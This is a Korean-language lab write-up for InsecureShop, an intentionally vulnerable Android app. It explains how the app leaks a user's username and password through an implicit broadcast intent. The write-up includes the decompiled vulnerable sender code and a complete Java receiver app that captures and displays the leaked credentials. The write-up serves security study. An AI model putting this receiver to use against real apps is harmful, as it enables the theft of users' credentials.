# [InsecureShop] 12. Use of Implicit Intent to Send Broadcast with Sensitive Data (민감 데이터를 담은 브로드캐스트의 암묵적 인텐트 사용)

- **취약점 유형:** Implicit Intent Broadcast of Sensitive Data
- **사용 도구:** JADX / BlueStacks / Android Studio
- **CWE:** CWE-927 (Use of Implicit Intent for Sensitive Communication)

---

## 1. Description (문제 개요)

> The use of Implicit intent can allow third-party apps to steal credentials.

암묵적 인텐트를 사용하면 제3자 앱이 자격 증명을 탈취할 수 있습니다.

## 2. 분석 및 풀이 과정

제목에서 힌트가 되는 단어 : 브로드캐스트 / 전송 / 암묵적 인텐트

암묵적 인텐트 : 컴포넌트를 지정하지 않고 액션이나 데이터만 선언해서 시스템이 적절한 앱 컴포넌트를 찾아 실행하게 하는 방식입니다.

broadcast만 전역검색하면 결과가 너무 많아서 정규식을 사용해서 전송/브로드캐스트 두 단어 모두 포함하는 결과를 검색합니다.

![image.png](images/image.png)

broadcast로 intent를 전송하는 부분을 전수확인 했더니 AboutUsActivity에서 “암묵적/자격증명” 키워드를 추가로 만족합니다. 그리고 exported=true 설정으로 인해 외부에서 접근도 가능합니다.

```java
**[AndroidManifest.xml]**

<activity
    android:name="com.insecureshop.AboutUsActivity"
    android:exported="true"/>
```

AboutUsActivity를 보면 로그인 여부를 확인한 후 로그인이 되어 있지 않다면 크래시를 발생시킵니다.
로그인이 되어있다면 아래 코드를 실행합니다. username과 password를 Extra에 담아서 액션명이 “com.insecureshop.action.BROADCAST”인 모든 컴포넌트에게 전달합니다.

```java
**[AboutUsActivity]**

public final void onSendData(View view) {
    Intrinsics.checkParameterIsNotNull(view, "view");
    String userName = Prefs.INSTANCE.getUsername();
    if (userName == null) {
        Intrinsics.throwNpe();
    }
    String password = Prefs.INSTANCE.getPassword();
    if (password == null) {
        Intrinsics.throwNpe();
    }
    Intent intent = new Intent("com.insecureshop.action.BROADCAST");
    intent.putExtra("username", userName);
    intent.putExtra("password", password);
    sendBroadcast(intent);
    TextView textView = (TextView) _$_findCachedViewById(R.id.textView);
    Intrinsics.checkExpressionValueIsNotNull(textView, "textView");
    textView.setText("InsecureShop is an intentionally designed vulnerable android app built in Kotlin.");
}

```

해당 기능을 이용하려면 onSendData함수가 실행되어야 합니다. 검색해보면 해당 함수를 버튼을 통해 실행하는 .xml파일 2개가 나옵니다. 이름이 activity_about_us.xml인 파일이 분석중인 AboutUsActivity와 매칭된다고 생각해 들어가보니 버튼 id가 send_data_to_broadcast로 일치합니다.

![image.png](images/image_1.png)

```xml
**[activity_about_us.xml]**

<?xml version="1.0" encoding="utf-8"?>
<androidx.constraintlayout.widget.ConstraintLayout xmlns:android="http://schemas.android.com/apk/res/android" xmlns:app="http://schemas.android.com/apk/res-auto"
    android:layout_width="match_parent"
    android:layout_height="match_parent">
    <TextView
        android:textSize="18sp"
        android:gravity="center"
        android:id="@+id/textView"
        android:layout_width="0dp"
        android:layout_height="wrap_content"
        app:layout_constraintBottom_toBottomOf="parent"
        app:layout_constraintEnd_toEndOf="parent"
        app:layout_constraintStart_toStartOf="parent"
        app:layout_constraintTop_toTopOf="parent"/>
    <Button
        android:id="@+id/send_data_to_broadcast"
        android:layout_width="wrap_content"
        android:layout_height="wrap_content"
        android:layout_marginBottom="20dp"
        android:text="About InsecureShop"
        android:onClick="onSendData"
        app:layout_constraintBottom_toTopOf="@+id/textView"
        app:layout_constraintEnd_toEndOf="parent"
        app:layout_constraintStart_toStartOf="parent"
        app:layout_constraintTop_toTopOf="parent"
        app:layout_constraintVertical_bias="1"
        style="@style/AppButton"/>
</androidx.constraintlayout.widget.ConstraintLayout>
```

해당 버튼이 어디에서 사용되는지 검색해봤더니 AboutUsActivity가 생성될 때 함께 나타납니다.

![image.png](images/image_2.png)

메인 액티비티가 생성되면 '대기 중...'이라는 안내 문구를 TextView 형식의 logView에 띄웁니다. 그리고 IntentFilter형식의 filter객체를 만들어 어떤 액션을 받을지 지정합니다.  ContextCompat.registerReceiver()함수를 사용해서 조건에 만족하는 브로드캐스트를 받으려하는 객체가 있다고 시스템에게 알려줍니다. 함수의 파라미터로는 [컨텍스트, 브로드캐스트가 도착하면 호출할 리시버 객체, 어떤 브로드캐스트를 받을지 거르는 필터, 다른 앱이 보내는 브로드캐스트도 받을지]를 사용합니다.

필터에 맞는 브로드캐스트가 도착하면 시스템이 receiver의 onReceive()를 호출합니다. 그러면 리시버는 넘겨받은 intent에서 Extra(username,password)를 logView에 추가합니다.

```java
**[Test App - MainActivity.java]**

package com.implict_intent;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Bundle;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class MainActivity extends AppCompatActivity {
    private static final String TARGET_ACTION = "com.insecureshop.action.BROADCAST";

    private TextView logView;

    private final BroadcastReceiver receiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            String username = intent.getStringExtra("username");
            String password = intent.getStringExtra("password");

            String time = new SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(new Date());
            logView.append("[" + time + "] 탈취 성공\n"
                    + "  username = " + username + "\n"
                    + "  password = " + password + "\n\n");
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        logView = findViewById(R.id.logView);
        logView.setText("대기 중... InsecureShop이 브로드캐스트를 보내면 아래에 표시된다.\n\n");

        IntentFilter filter = new IntentFilter(TARGET_ACTION);

        ContextCompat.registerReceiver(
                this,
                receiver,
                filter,
                ContextCompat.RECEIVER_EXPORTED
        );
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        unregisterReceiver(receiver); // 해제 안 하면 메모리 누수 경고
    }
}
```

Test App을 `com.insecureshop.action.BROADCAST` 액션에 대한 수신 대기 상태로 둔 뒤, InsecureShop의 AboutUsActivity에서 ‘About InsecureShop’ 버튼을 누르면 onSendData가 호출되어 자격증명을 담은 암묵적 브로드캐스트를 전송합니다. 이때 Test App의 onReceive()가 해당 브로드캐스트를 수신하여, intent의 Extra에 담긴 username과 password 값이 화면(logView)에 그대로 출력되는 것을 확인했습니다.

![데모: 암묵적 브로드캐스트로 자격증명 탈취](images/demo.gif)

## 3. Impact (파급효과)

**실제로 가능한 것**

- 권한이나 루팅이 필요없이 자격증명 평문 탈취가 가능합니다.

**추가로 가능할 수 있는 것**

- 탈취한 자격증명으로 다른 서비스에서 재사용이 가능합니다.

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - Broadcast를 다른 앱에 보내거나 다른 앱에서 받을 수 있습니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)
